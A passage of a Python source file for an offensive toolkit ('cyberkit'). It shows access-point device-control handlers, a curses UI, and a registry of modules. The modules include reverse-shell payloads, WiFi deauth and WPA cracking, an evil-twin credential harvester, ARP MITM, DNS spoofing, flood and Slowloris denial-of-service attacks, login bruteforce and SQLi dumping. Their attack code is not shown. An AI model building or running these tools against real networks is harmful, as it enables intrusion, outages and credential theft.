            emit("usage: ctrl action=block mac=aa:bb:cc:dd:ee:ff", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        _ctrl_iptables("ensure")
        rc, err = _ctrl_iptables("block", mac)
        if mac not in rules["blocked"]:
            rules["blocked"].append(mac)
            _ctrl_rules_write(rules)
        emit("blocked %s" % mac, "ok" if rc == 0 else "err")
        if rc != 0:
            emit(str(err)[:160], "err")
        else:
            emit("the device keeps its association but its traffic is dropped", "info")
        return

    if action == "allow":
        if not _ctrl_valid_mac(mac):
            emit("usage: ctrl action=allow mac=aa:bb:cc:dd:ee:ff", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        _ctrl_iptables("ensure")
        rc, err = _ctrl_iptables("allow", mac)
        rules["blocked"] = [m for m in rules["blocked"] if m != mac]
        _ctrl_rules_write(rules)
        emit("unblocked %s" % mac, "ok" if rc == 0 else "err")
        if rc != 0:
            emit(str(err)[:160], "err")
        return

    if action == "isolate":
        if not _ctrl_valid_mac(mac):
            emit("usage: ctrl action=isolate mac=aa:bb:cc:dd:ee:ff", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        _ctrl_iptables("ensure")
        rc, err = _ctrl_iptables("isolate", mac)
        if mac not in rules["isolated"]:
            rules["isolated"].append(mac)
            _ctrl_rules_write(rules)
        emit("isolated %s from the rest of the LAN" % mac, "ok" if rc == 0 else "err")
        if rc != 0:
            emit(str(err)[:160], "err")
        return

    if action == "unisolate":
        if not _ctrl_valid_mac(mac):
            emit("usage: ctrl action=unisolate mac=...", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        _ctrl_iptables("ensure")
        rc, err = _ctrl_iptables("unisolate", mac)
        rules["isolated"] = [m for m in rules["isolated"] if m != mac]
        _ctrl_rules_write(rules)
        emit("isolation removed for %s" % mac, "ok" if rc == 0 else "err")
        return

    if action == "quota":
        if not _ctrl_valid_mac(mac):
            emit("usage: ctrl action=quota mac=... kbps=512", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        ok, why = _ctrl_quota(mac, kbps, iface)
        if kbps > 0:
            rules["quota_kbps"][mac] = kbps
        else:
            rules["quota_kbps"].pop(mac, None)
        _ctrl_rules_write(rules)
        emit("quota %s -> %s" % (mac, why), "ok" if ok else "err")
        if not ok:
            emit("set iface= to the AP interface if it was not auto-detected", "info")
        return

    if action == "kick":
        if not mac and not host:
            emit("usage: ctrl action=kick mac=... or host=...", "err")
            return
        if not _need_root("ctrl", cfg, emit):
            return
        target = mac
        if not target and host:
            for m, d in _ctrl_collect(iface).items():
                if d.get("host") == host or d.get("ip") == host:
                    target = m
                    break
        if not target:
            emit("no device matched %r" % host, "err")
            return
        _run_sh("ip neigh del %s dev %s 2>/dev/null; true" %
                (shlex.quote(target), shlex.quote(iface or "wlan0")),
                root=True, timeout=10)
        emit("evicted %s from the neighbour table (it will re-associate)" % target, "ok")
        emit("to keep it out, use action=block", "info")
        return

    if action == "rules":
        emit("blocked   %s" % (", ".join(rules["blocked"]) or "none"), "out")
        emit("isolated  %s" % (", ".join(rules["isolated"]) or "none"), "out")
        if rules["quota_kbps"]:
            for m, k in rules["quota_kbps"].items():
                emit("quota     %s -> %d kbps" % (m, k), "out")
        else:
            emit("quota     none", "out")
        emit("file: %s" % _CTRL_RULES, "info")
        return

    if action == "flush":
        if not _need_root("ctrl", cfg, emit):
            return
        _ctrl_iptables("ensure")
        _ctrl_iptables("flush")
        rules["blocked"] = []
        rules["isolated"] = []
        rules["quota_kbps"] = {}
        _ctrl_rules_write(rules)
        emit("all device rules cleared", "ok")
        return

    emit("action must be status/roster/list/watch/block/allow/isolate/unisolate/"
         "quota/kick/rules/flush", "err")


def t_captive(cfg, emit):
    """Device enrolment for the portal: identify a joining device, consent-first."""
    action = (cfg.get("action") or "status").strip().lower()
    iface = _ctrl_ap_iface()
    if action == "status":
        emit("portal enrolment", "info")
        emit("ap iface   %s" % (iface or "not running"), "ok" if iface else "err")
        devices = _ctrl_collect(iface)
        emit("devices    %d seen" % len(devices), "out")
        if not os.path.exists(_SOFTAP_STATE):
            emit("soft ap is not running - start it with: softap action=start", "info")
            return
        rules = _ctrl_rules_read()
        for m, d in sorted(devices.items()):
            state = "BLOCKED" if m in rules["blocked"] else "allowed"
            emit("  %-18s %-16s %-12s %s" %
                 (m, d.get("ip", "-"), (d.get("vendor") or "-")[:12], state), "out")
        emit("enrolment records no credentials; the device must accept the terms", "info")
        return
    if action == "list":
        data = _ctrl_roster_read()
        if not data:
            emit("no enrolled devices", "info")
            return
        for mac, rec in sorted(data.items()):
            emit("%-18s %-14s %s" % (mac, rec.get("name", "-"),
                                      rec.get("accepted", "")), "out")
        emit("file: %s" % _CTRL_ROSTER, "info")
        return
    emit("action must be status/list", "err")


# --------------------------------------------------------------------------------------
# registry
# --------------------------------------------------------------------------------------
TOOLS = [
    dict(key="portscan", name="Port Scanner", cat="NET", desc="threaded TCP connect scan",
         fields=[("host", "host / ip", "127.0.0.1"), ("ports", "ports (1-1024 or 22,80)", "1-1024"),
                 ("threads", "threads", "150")], func=t_portscan),
    dict(key="banner", name="Banner Grab", cat="NET", desc="service banner + fingerprint",
         fields=[("host", "host", "127.0.0.1"), ("port", "port", "22")], func=t_banner),
    dict(key="tls", name="TLS Cert", cat="NET", desc="certificate, protocol, cipher inspector",
         fields=[("host", "host", "example.com"), ("port", "port", "443")], func=t_ssl),
    dict(key="cidr", name="CIDR Sweep", cat="NET", desc="host discovery / port sweep over a subnet",
         fields=[("cidr", "cidr", "192.168.1.0/24"), ("ports", "ports (blank=PTR check)", ""),
                 ("threads", "threads", "64")], func=t_cidr),
    dict(key="reverseip", name="Reverse IP", cat="NET", desc="PTR lookup for an address",
         fields=[("ip", "ip", "8.8.8.8")], func=t_reverseip),
    dict(key="subenum", name="Subdomain Enum", cat="RECN", desc="resolve subdomains from a wordlist",
         fields=[("domain", "domain", "example.com"), ("wordlist", "wordlist (blank=builtin)", "")], func=t_subenum),
    dict(key="dns", name="DNS Lookup", cat="RECN", desc="A/AAAA/MX/NS/TXT via raw UDP",
         fields=[("domain", "domain", "example.com"), ("type", "type (A/AAAA/MX/NS/TXT)", "A")], func=t_dns),
    dict(key="dnsxfr", name="Zone Transfer", cat="RECN", desc="attempt AXFR against the NS",
         fields=[("domain", "domain", "example.com"), ("ns", "ns (blank=auto)", "")], func=t_axfr),
    dict(key="takeover", name="Takeover Check", cat="RECN", desc="dangling CNAME detection",
         fields=[("domain", "domain", "sub.example.com")], func=t_takeover),
    dict(key="whois", name="WhoIs", cat="RECN", desc="domain registration via whois",
         fields=[("domain", "domain", "example.com")], func=t_whois),
    dict(key="http", name="HTTP Headers", cat="WEB", desc="status, headers, body head",
         fields=[("url", "url", "example.com")], func=t_http),
    dict(key="secheaders", name="Header Audit", cat="WEB", desc="security header / CORS / leak audit",
         fields=[("url", "url", "example.com")], func=t_headers_audit),
    dict(key="methods", name="HTTP Methods", cat="WEB", desc="OPTIONS/TRACE/PUT/DELETE probe",
         fields=[("url", "url", "example.com")], func=t_methods),
    dict(key="sqli", name="SQLi Probe", cat="WEB", desc="error-based + time-blind checks",
         fields=[("url", "url with param, e.g. http://t/?id=1", "")], func=t_sqli),
    dict(key="xss", name="XSS Probe", cat="WEB", desc="reflection test",
         fields=[("url", "url with param", "")], func=t_xss),
    dict(key="lfi", name="LFI / Traversal", cat="WEB", desc="path traversal payload probe",
         fields=[("url", "url with param", "")], func=t_lfi),
    dict(key="dirbrute", name="Dir Brute", cat="WEB", desc="HTTP path enumeration",
         fields=[("url", "url", "example.com"), ("wordlist", "wordlist (blank=builtin)", "")], func=t_dirbrute),
    dict(key="fuzz", name="Fuzzer", cat="WEB", desc="replace FUZZ in a url with a wordlist",
         fields=[("url", "url with FUZZ", "http://example.com/FUZZ"), ("wordlist", "wordlist (blank=builtin)", "")], func=t_fuzz),
    dict(key="jwt", name="JWT Inspect", cat="WEB", desc="decode header/payload, flag alg=none",
         fields=[("token", "jwt", "")], func=t_jwt),
    dict(key="hashid", name="Hash Identify", cat="CRYP", desc="guess algorithm by shape",
         fields=[("hash", "hash", "")], func=t_hashid),
    dict(key="hashcrack", name="Hash Crack", cat="CRYP", desc="dictionary attack md5/sha1/sha256/sha512",
         fields=[("hash", "hash", ""), ("wordlist", "wordlist (blank=builtin)", "")], func=t_hashcrack),
    dict(key="hashgen", name="Hash Generate", cat="CRYP", desc="hash a string with 8 algorithms",
         fields=[("text", "text", "")], func=t_hashgen),
    dict(key="encode", name="Encode / Decode", cat="CRYP", desc="b64/hex/url/rot13/binary",
         fields=[("mode", "b64e b64d hexe hexd urle urld rot13 bin", "b64e"), ("text", "text", "")], func=t_encode),
    dict(key="rot", name="Caesar Brute", cat="CRYP", desc="all 26 shifts",
         fields=[("text", "text", "")], func=t_rot),
    dict(key="xor", name="XOR Brute", cat="CRYP", desc="key xor or single-byte brute",
         fields=[("text", "text", ""), ("key", "key (hex/ascii, blank=brute)", "")], func=t_xor),
    dict(key="passgen", name="Password Gen", cat="CRYP", desc="strong random generator",
         fields=[("count", "count", "10"), ("length", "length", "16")], func=t_passgen),
    dict(key="wordlist", name="Wordlist Gen", cat="CRYP", desc="mask/charset combination generator",
         fields=[("charset", "charset", "abc012"), ("min", "min len", "1"), ("max", "max len", "3"),
                 ("output", "output path (blank=preview)", "")], func=t_wordlist),
    dict(key="payload", name="Payload Gen", cat="EXPL", desc="reverse shells: bash python perl php nc ps",
         fields=[("lhost", "lhost", "10.0.0.1"), ("lport", "lport", "4444"),
                 ("type", "type (all/bash/python/perl/php/nc/powershell)", "all")], func=t_payload),
    dict(key="wifi", name="WiFi Recon", cat="WIFI", desc="android scan results via cmd wifi",
         fields=[], func=t_wifi),
    dict(key="waf", name="WAF Detect", cat="WEB", desc="fingerprint WAF + block behaviour",
         fields=[("url", "url", "example.com")], func=t_waf),
    dict(key="techfp", name="Tech Fingerprint", cat="WEB", desc="CMS / framework / server detect",
         fields=[("url", "url", "example.com")], func=t_techfp),
    dict(key="fullscan", name="FULL SCAN", cat="WEB", desc="headers+tech+waf+cors+cookies+robots+redirect",
         fields=[("url", "url", "example.com")], func=t_fullscan),
    dict(key="redirect", name="Open Redirect", cat="WEB", desc="redirect payload probe",
         fields=[("url", "url with param", "")], func=t_redirect),
    dict(key="ssrf", name="SSRF Probe", cat="WEB", desc="internal/metadata target probe",
         fields=[("url", "url with param", "")], func=t_ssrf),
    dict(key="crlf", name="CRLF Inject", cat="WEB", desc="header injection probe",
         fields=[("url", "url with param", "")], func=t_crlf),
    dict(key="cmdi", name="Cmd Inject", cat="WEB", desc="time-based command injection",
         fields=[("url", "url with param", "")], func=t_cmdi),
    dict(key="cors", name="CORS Check", cat="WEB", desc="origin reflection + credentials",
         fields=[("url", "url", "example.com")], func=t_cors),
    dict(key="cookies", name="Cookie Audit", cat="WEB", desc="HttpOnly/Secure/SameSite flags",
         fields=[("url", "url", "example.com")], func=t_cookies),
    dict(key="graphql", name="GraphQL Probe", cat="WEB", desc="introspection enabled?",
         fields=[("url", "graphql endpoint", "http://example.com/graphql")], func=t_graphql),
    dict(key="jsapi", name="JS Endpoint Harvest", cat="RECN", desc="pull api paths from page scripts",
         fields=[("url", "url", "example.com")], func=t_jsapi),
    dict(key="emailsec", name="Email Security", cat="RECN", desc="SPF / DMARC posture",
         fields=[("domain", "domain", "example.com")], func=t_emailsec),
    dict(key="robots", name="Robots / Sitemap", cat="RECN", desc="robots + sitemap + security.txt",
         fields=[("url", "url", "example.com")], func=t_robots),
    dict(key="tlsscan", name="TLS Version Scan", cat="NET", desc="which TLS versions are offered",
         fields=[("host", "host", "example.com")], func=t_tlsscan),
    dict(key="loadtest", name="Load Test (own)", cat="EXPL", desc="bounded load test - lab hosts only",
         fields=[("url", "url", "http://127.0.0.1:8080/"), ("seconds", "seconds", "10"),
                 ("threads", "threads", "20")], func=t_loadtest),
    dict(key="wifiatk", name="WiFi Assault", cat="WIFI", desc="monitor mode + deauth injection (root)",
         fields=[("iface", "iface (blank=auto)", ""), ("bssid", "bssid / all", "ff:ff:ff:ff:ff:ff"),
                 ("count", "frames", "2000"), ("mode", "mode sweep/client/target", "sweep")], func=t_wifiatk),
    dict(key="handshake", name="Handshake Capture", cat="WIFI", desc="sniff EAPOL to pcap (root)",
         fields=[("iface", "iface (blank=auto)", ""), ("bssid", "bssid filter (blank=all)", ""),
                 ("seconds", "seconds", "60"), ("output", "pcap path (blank=auto)", "")], func=t_handshake),
    dict(key="wpacrack", name="WPA Cracker", cat="WIFI", desc="offline handshake / PMKID crack",
         fields=[("pcap", "pcap file", "~/cyberkit/handshake.pcap"), ("ssid", "ssid", ""),
                 ("wordlist", "wordlist (blank=builtin)", "")], func=t_wpacrack),
    dict(key="wpspin", name="WPS PIN Forge", cat="WIFI", desc="default PIN algorithms + reaver",
         fields=[("bssid", "bssid", ""), ("iface", "iface (blank=auto)", "")], func=t_wpspin),
    dict(key="wifikeys", name="Saved WiFi Keys", cat="WIFI", desc="dump stored networks (root)",
         fields=[], func=t_wifikeys),
    dict(key="eviltwin", name="Evil Twin Portal", cat="WIFI", desc="captive portal credential harvester",
         fields=[("port", "port", "8080"), ("ssid", "portal ssid", "Free_WiFi")], func=t_eviltwin),
    dict(key="arpmitm", name="ARP MITM", cat="MITM", desc="poison + forward + harvest http creds (root)",
         fields=[("iface", "iface (blank=auto)", ""), ("target", "victim ip", ""),
                 ("gateway", "gateway ip", ""), ("seconds", "seconds", "60")], func=t_arpmitm),
    dict(key="dnsspoof", name="DNS Spoof", cat="MITM", desc="forge dns answers inline (root)",
         fields=[("iface", "iface (blank=auto)", ""), ("domain", "domain", ""), ("ip", "answer ip", ""),
                 ("seconds", "seconds", "60")], func=t_dnsspoof),
    dict(key="httpflood", name="HTTP Flood", cat="ATK", desc="keep-alive request storm",
         fields=[("url", "url", ""), ("threads", "threads", "50"), ("seconds", "seconds", "30"),
                 ("method", "method GET/POST/MIX", "MIX")], func=t_httpflood),
    dict(key="slowloris", name="Slowloris", cat="ATK", desc="socket exhaustion, hold connections",
         fields=[("url", "url", ""), ("sockets", "sockets", "200"), ("seconds", "seconds", "60")], func=t_slowloris),
    dict(key="synflood", name="SYN Flood", cat="ATK", desc="raw spoofed syn storm (root)",
         fields=[("host", "host", ""), ("port", "port", "80"), ("threads", "threads", "20"),
                 ("seconds", "seconds", "30")], func=t_synflood),
    dict(key="tlsflood", name="TLS Flood", cat="ATK", desc="handshake exhaustion storm",
         fields=[("host", "host", ""), ("port", "port", "443"), ("threads", "threads", "100"),
                 ("seconds", "seconds", "30")], func=t_tlsflood),
    dict(key="smash", name="SERVER SMASH", cat="ATK", desc="all layers at once: http+slow+tls+syn",
         fields=[("url", "url", ""), ("seconds", "seconds", "30")], func=t_smash),
    dict(key="smuggle", name="Request Smuggle", cat="ATK", desc="CL.TE / TE.CL desync probe",
         fields=[("url", "url", "")], func=t_smuggle),
    dict(key="cachepoison", name="Cache Poison", cat="ATK", desc="unkeyed header reflection + cache",
         fields=[("url", "url", "")], func=t_cachepoison),
    dict(key="wafevade", name="WAF Evade", cat="ATK", desc="mutation matrix vs a payload",
         fields=[("url", "url with FUZZ", "http://example.com/?q=FUZZ"),
                 ("payload", "payload", "<script>alert(1)</script>")], func=t_wafevade),
    dict(key="bruteforce", name="Login Bruteforce", cat="ATK", desc="form brute with csrf harvest",
         fields=[("url", "login url", ""), ("users", "users (comma)", "admin"),
                 ("fields", "field names user,pass", "username,password"),
                 ("wordlist", "wordlist (blank=builtin)", ""), ("success", "success marker (optional)", ""),
                 ("threads", "threads", "10")], func=t_bruteforce),
    dict(key="sqlixt", name="SQLi Extract", cat="ATK", desc="union dump: db, tables, columns, rows",
         fields=[("url", "url with param", "")], func=t_sqlixt),
    dict(key="shelllisten", name="Shell Listener", cat="ATK", desc="catch a reverse shell, run commands",
         fields=[("port", "port", "4444"), ("cmds", "cmds (; separated)", "id; uname -a; whoami"),
                 ("seconds", "seconds", "60")], func=t_shelllisten),
    dict(key="btrecon", name="BT Recon", cat="BT", desc="adapter, bonded + live BLE scan",
         fields=[("seconds", "scan seconds", "12")], func=t_btrecon),
    dict(key="btconnect", name="BT Connect", cat="BT", desc="pair / connect / trust by mac",
         fields=[("mac", "mac", ""), ("action", "pair/connect/trust/remove/info", "connect")], func=t_btconnect),
    dict(key="btspam", name="BT Spam", cat="BT", desc="fake BLE pairing popups (root)",
         fields=[("iface", "hci iface", "hci0"), ("type", "apple/samsung/google/windows/all", "all"),
                 ("seconds", "seconds", "30")], func=t_btspam),
    dict(key="tvscan", name="TV Scan", cat="IOT", desc="find smart TVs on the local subnet",
         fields=[("subnet", "subnet (blank=auto)", "")], func=t_tvscan),
    dict(key="tvctl", name="TV Control", cat="IOT", desc="power, volume, nav via roku/samsung/lg/adb",
         fields=[("ip", "tv ip", ""), ("mac", "mac for wake-on-lan", ""),
                 ("action", "on/off/volup/voldown/mute/home/back/up/down/left/right/ok/netflix/youtube/input/info", "info"),
                 ("method", "auto/roku/samsung/lg/adb", "auto")], func=t_tvctl),
    dict(key="btpower", name="BT Power", cat="BT", desc="bluetooth adapter on / off / state (root)",
         fields=[("action", "on/off/status", "status")], func=t_btpower),
    dict(key="softap", name="Fake WiFi", cat="WIFI", desc="real visible AP + captive portal test",
         fields=[("action", "start/stop/status/probe", "start"), ("ssid", "ssid", "CyberKit_Test"),
                 ("pass", "wpa2 pass (blank=open)", "12345678"), ("band", "2/5/6/any", "2"),
                 ("seconds", "seconds", "600")], func=t_softap),
    dict(key="flipper", name="Flipper Suite", cat="FLIP", desc="status matrix for every flipper feature",
         fields=[("action", "status/apps", "status")], func=t_flipper),
    dict(key="ir", name="Infrared TX", cat="FLIP", desc="real IR blaster (consumer_ir HAL) + .ir files",
         fields=[("action", "probe/send/button/file/parse/list/universal", "probe"),
                 ("protocol", "NEC/NECext/Samsung32/SIRC/SIRC15/SIRC20/JVC/RC5", "NEC"),
                 ("address", "address (hex or bytes)", "08 00 00 00"),
                 ("command", "command (hex or bytes)", "05 00 00 00"),
                 ("brand", "samsung/lg/sony", "samsung"), ("button", "power/volup/voldown/mute/...", "power"),
                 ("file", ".ir file (blank=cyberkit/ir/tv.ir)", ""),
                 ("repeats", "repeats", "1"), ("carrier", "carrier hz (0=auto)", "0"),
                 ("delay", "delay between frames (s)", "1.5")], func=t_ir),
    dict(key="subghz", name="Sub-GHz Lab", cat="FLIP", desc=".sub codec, raw analyser, Princeton gen",
         fields=[("action", "parse/analyze/gen/status", "parse"), ("file", ".sub file", ""),
                 ("protocol", "Princeton", "Princeton"), ("bit", "bits", "24"), ("key", "key (int or hex)", "0"),
                 ("te", "te us", "403"), ("frequency", "frequency hz", "433920000"),
                 ("preset", "preset", "FuriHalSubGhzPresetOok650Async"),
                 ("output", "output .sub (blank=generated.sub)", "")], func=t_subghz),
    dict(key="rfid", name="125kHz RFID", cat="FLIP", desc="EM4100 / T5577 / .rfid codec",
         fields=[("action", "parse/decode/t5577/gen/status", "parse"), ("file", ".rfid file", ""),
                 ("data", "5 data bytes", "01 02 03 04 05"), ("output", "output .rfid", "")], func=t_rfid),
    dict(key="nfc", name="NFC Lab", cat="FLIP", desc=".nfc files, NDEF records, mifare dictionary",
         fields=[("action", "status/keys/ndef/parse/gen", "status"), ("file", ".nfc file", ""),
                 ("uid", "uid bytes (gen)", "01 02 03 04"), ("text", "ndef text", ""),
                 ("uri", "ndef uri", ""), ("output", "output .nfc", "")], func=t_nfc),
    dict(key="ibutton", name="iButton", cat="FLIP", desc="Dallas CRC + .ibtn codec",
         fields=[("action", "parse/crc/gen/status", "parse"), ("file", ".ibtn file", ""),
                 ("data", "7 serial bytes", "01 02 03 04 05 06 07"),
                 ("output", "output .ibtn", "")], func=t_ibutton),
    dict(key="badusb", name="Bad USB", cat="FLIP", desc="DuckyScript -> HID reports (live HID only)",
         fields=[("action", "compile/check/payloads/run", "compile"), ("preset", "hello/notepad/lock/terminal", "hello"),
                 ("script", "inline duckyscript", ""), ("file", "script file", ""),
                 ("output", "output report file", ""), ("default_delay", "default delay ms", "0"),
                 ("confirm", "run needs YES", "")], func=t_badusb),
    dict(key="gpio", name="GPIO Map", cat="FLIP", desc="flipper pinout + phone port probe",
         fields=[("action", "pins/probe/uart", "pins")], func=t_gpio),
    dict(key="ai", name="Coder135 AI", cat="AI", desc="local operator assistant - explains + drives modules",
         fields=[("action", "status/ask/explain/suggest/op/chat/models/model/offline/bundle",
                  "status"),
                 ("q", "question or goal", ""), ("module", "module key (explain)", ""),
                 ("model", "model path to pin / bundle model", ""),
                 ("out", "bundle output file", ""),
                 ("run", "YES = execute the suggestion or chain", "")], func=t_ai),
    dict(key="omni", name="Omni Core", cat="AI", desc="persistent memory, persona, training export, vision",
         fields=[("action", "status/ask/chat/remember/recall/forget/learn/learn_file/"
                             "persona/models/train/vision/suggest", "status"),
                 ("q", "question / recall query / goal", ""),
                 ("content", "fact to remember / knowledge text", ""),
                 ("title", "knowledge title", ""),
                 ("file", "file or directory to ingest", ""),
                 ("image", "image path for vision", ""),
                 ("category", "memory / knowledge category", "general"),
                 ("tags", "memory tags", ""), ("key", "memory key (upsert)", ""),
                 ("id", "memory id (forget)", ""),
                 ("field", "persona field", ""), ("value", "persona value", ""),
                 ("run", "YES = execute the suggestion", "")], func=t_omni),
    dict(key="scriptscan", name="Script Scanner", cat="LAB", desc="static analysis of untrusted scripts/zips, never executes",
         fields=[("action", "scan/list", "scan"),
                 ("path", "file or directory", "~/.antigem/uploads")], func=t_scriptscan),
    dict(key="combo", name="Combo Parser", cat="LAB", desc="dedupe + stats for email:pass lists, offline only",
         fields=[("action", "stats/dedupe/domains", "stats"),
                 ("file", "combo file", ""), ("output", "dedupe output", "")], func=t_combo),
    dict(key="phonelab", name="Phone Lab", cat="LAB", desc="normalize and validate phone numbers, sends nothing",
         fields=[("action", "parse/batch", "parse"), ("number", "phone number", ""),
                 ("file", "batch file", "")], func=t_phonelab),
    dict(key="ctrl", name="Device Control", cat="CTRL", desc="roster, block, throttle and isolate devices on your own AP",
         fields=[("action", "status/roster/watch/block/allow/isolate/unisolate/"
                             "quota/kick/rules/flush", "status"),
                 ("mac", "target mac address", ""),
                 ("host", "target hostname or ip", ""),
                 ("iface", "interface (auto: the soft ap)", ""),
                 ("kbps", "bandwidth cap in kbps", "0"),
                 ("seconds", "watch duration", "30")], func=t_ctrl),
    dict(key="captive", name="Portal Enrolment", cat="CTRL", desc="identify devices joining your captive portal",
         fields=[("action", "status/list", "status")], func=t_captive),
]
TOOL_BY_KEY = {t["key"]: t for t in TOOLS}

# --------------------------------------------------------------------------------------
# curses UI
# --------------------------------------------------------------------------------------
SKULL = [
    r'      .-"""-.       ',
    r'     / .===. \      ',
    r'     \/ 6 6 \/      ',
    r'     ( \___/ )      ',
    r'___ooo__V__ooo______',
]


def _local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(0.2)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "-"


def _boot_lines():
    lines = [("cyberkit 3.8 // coder135 core", "info")]
    lines.append(("python %s  //  %d modules  //  %d categories" %
                  (sys.version.split()[0], len(TOOLS), len(CAT_ORDER)), "ok"))
    b, m = _ai_bin(), _omni_model()
    if b and m:
        lines.append(("ai %s  %.0f MB  llama.cpp local" %
                      (os.path.basename(m), os.path.getsize(m) / 1048576.0), "ok"))
    else:
        lines.append(("ai model missing - drop a .gguf in ~/models/gguf", "err"))
    try:
        st = _omni_stats()
        okv, why = _omni_vision_check()
        lines.append(("omni %d facts / %d docs  //  vision %s" %
                      (st["memories"], st["knowledge"], "ready" if okv else "projector only"),
                      "ok" if okv else "info"))
    except Exception:
        lines.append(("omni memory unavailable", "err"))
    lines.append(("ir %s" % ("/dev/lirc0 + consumer_ir HAL" if os.path.exists("/dev/lirc0")
                             else "no emitter"), "ok" if os.path.exists("/dev/lirc0") else "err"))
    lines.append(("root %s" % ("su available" if shutil.which("su") else "no su"), "ok"))
    lines.append(("uplink %s" % _local_ip(), "ok"))
    try:
        bat = None
        for n in os.listdir("/sys/class/power_supply"):
            f = "/sys/class/power_supply/%s/capacity" % n
            if os.path.exists(f):
                bat = open(f).read().strip()
                break
        lines.append(("battery %s%%  storage %.1f GB free" %
                      (bat or "?", shutil.disk_usage(os.path.expanduser("~")).free / 1073741824.0), "ok"))
    except Exception:
        lines.append(("battery ?  storage ?", "info"))
    lines.append(("session log ~/cyberkit/session.jsonl", "ok"))
    lines.append(("operator assistant armed - press ^A", "info"))
    return lines


CAT_PAIR = {"NET": 5, "RECN": 3, "WEB": 1, "CRYP": 7, "EXPL": 8,
            "WIFI": 5, "MITM": 8, "ATK": 4, "BT": 9, "IOT": 7, "FLIP": 9, "AI": 6,
            "LAB": 11, "CTRL": 4}
CAT_ORDER = ["AI", "NET", "RECN", "WEB", "CRYP", "EXPL", "WIFI", "MITM", "ATK",
             "BT", "IOT", "FLIP", "CTRL", "LAB"]
TABS = ["ALL"] + CAT_ORDER
BOOT_LINES = _boot_lines()


class App:
    def __init__(self, stdscr):
        self.scr = stdscr
        try:
            self.scr.timeout(250)   # repaint on a timer, not only on keypress
        except Exception:
            pass
        self.sel = 0
        self.side_off = 0
        self.tool = TOOLS[0]
        self.field_idx = 0
        self.field_off = 0
        self.buffers = {}
        self.out, self.tags, self.tss = [], [], []
        self.scroll = 0
        self.q = queue.Queue()
        self.running = True
        self.status = "ARMED"
        self.frame = 0
        self.boot = True
        self.boot_i = 0
        self.boot_wait = 0
        self.cat_filter = None
        self.tab_idx = 0
        self.mouse_ok = False
        self.tab_picker = False
        self.tabs_hit = []      # (x0, x1, index) for the tab bar
        self.side_hit = []      # (y0, y1, tool index) for the sidebar
        self.field_hit = []     # (y, field index) for the input rows
        self.query = ""
        self.searching = False
        self.help_open = False
        self.ops = 0
        self.errs = 0
        self.ran = {}
        self.last = None
        self.t0 = time.time()
        self._m = None
        self._m_at = 0.0
        self._cpu_prev = None
        self._net = []
        self._net_at = 0.0
        self.analyst = _ai_brief(self.tool["key"])
        self.ai_open = False
        self.ai_busy = False
        self.ai_input = ""
        self.ai_log = [{"role": "sys",
                        "text": "coder135 online. %d modules indexed. ask about a module "
                                "or state a goal." % len(TOOLS)}]
        self.ai_suggest = None
        self.ai_chain = []
        self.ai_scroll = 0
        self.ai_stream_idx = None
        self._reset_fields()
        self._init_colors()
        try:
            curses.curs_set(0)
        except Exception:
            pass
        try:
            curses.raw()
            curses.noecho()
            self.scr.keypad(True)
        except Exception:
            pass
        # touch support: ask the terminal to forward tap events
        try:
            curses.mousemask(curses.ALL_MOUSE_EVENTS | curses.REPORT_MOUSE_POSITION)
            self.mouse_ok = True
        except Exception:
            self.mouse_ok = False
        self.scr.nodelay(True)
        try:
            self.scr.timeout(70)
        except Exception:
            pass
        threading.Thread(target=_is_root, daemon=True).start()

    def _init_colors(self):
        self.color = curses.has_colors()
        if self.color:
            try:
                curses.start_color()
                curses.use_default_colors()
                curses.init_pair(1, curses.COLOR_GREEN, -1)
                curses.init_pair(2, curses.COLOR_BLACK, curses.COLOR_GREEN)
                curses.init_pair(3, curses.COLOR_GREEN, -1)
                curses.init_pair(4, curses.COLOR_RED, -1)
                curses.init_pair(5, curses.COLOR_CYAN, -1)
                curses.init_pair(6, curses.COLOR_WHITE, -1)
                curses.init_pair(7, curses.COLOR_YELLOW, -1)
                curses.init_pair(8, curses.COLOR_MAGENTA, -1)
                curses.init_pair(9, curses.COLOR_BLUE, -1)
                curses.init_pair(10, curses.COLOR_BLACK, curses.COLOR_RED)
                curses.init_pair(11, curses.COLOR_BLACK, curses.COLOR_CYAN)
                curses.init_pair(12, curses.COLOR_BLACK, curses.COLOR_YELLOW)
            except curses.error:
                self.color = False

    def attr(self, pair, extra=0):
        return (curses.color_pair(pair) | extra) if self.color else extra

    def _reset_fields(self):
        self.buffers = {f[0]: f[2] for f in self.tool["fields"]}
        self.field_idx = 0
        self.field_off = 0

    def _visible(self):
        q = self.query.lower()
        out = []
        for i, t in enumerate(TOOLS):
            if self.cat_filter and t["cat"] != self.cat_filter:
                continue
            if q and not (q in t["name"].lower() or q in t["key"] or
                          q in t["desc"].lower() or q in t["cat"].lower()):
                continue
            out.append(i)
        return out

    def _set_tab(self, idx):
        self.tab_idx = idx % len(TABS)
        self.cat_filter = None if TABS[self.tab_idx] == "ALL" else TABS[self.tab_idx]
        self.query = ""
        self.searching = False
        self.side_off = 0
        vis = self._visible()
        if vis:
            self.sel = vis[0]
            self.tool = TOOLS[self.sel]
            self._reset_fields()
            self.analyst = _ai_brief(self.tool["key"])
        self.out, self.tags, self.tss, self.scroll = [], [], [], 0
        self.status = "TAB %s  %d module%s" % (
            TABS[self.tab_idx], len(vis), "" if len(vis) == 1 else "s")

    def emit(self, text, tag="out"):
        self.q.put((text, tag))

    def _drain(self):
        while True:
            try:
                item = self.q.get_nowait()
            except queue.Empty:
                break
            payload, tag = item
            if tag == "aitok":
                idx = self.ai_stream_idx
                if idx is not None and 0 <= idx < len(self.ai_log):
                    if self.ai_log[idx]["role"] == "ai":
                        self.ai_log[idx]["text"] += str(payload)
                self.ai_scroll = 0
                continue
            if tag == "ainote":
                idx = self.ai_stream_idx
                if idx is None or idx > len(self.ai_log):
                    idx = len(self.ai_log)
                self.ai_log.insert(idx, {"role": "sys", "text": payload})
                self.ai_stream_idx = idx + 1
                continue
            if tag == "aisug":
                self.ai_suggest = payload
                continue
            if tag == "aichain":
                self.ai_chain = payload
                lines = ["CHAIN %d step(s):" % len(payload)]
                for i, s in enumerate(payload, 1):
                    lines.append("  %d. %s" % (i, s.get("cmd", s.get("key"))))
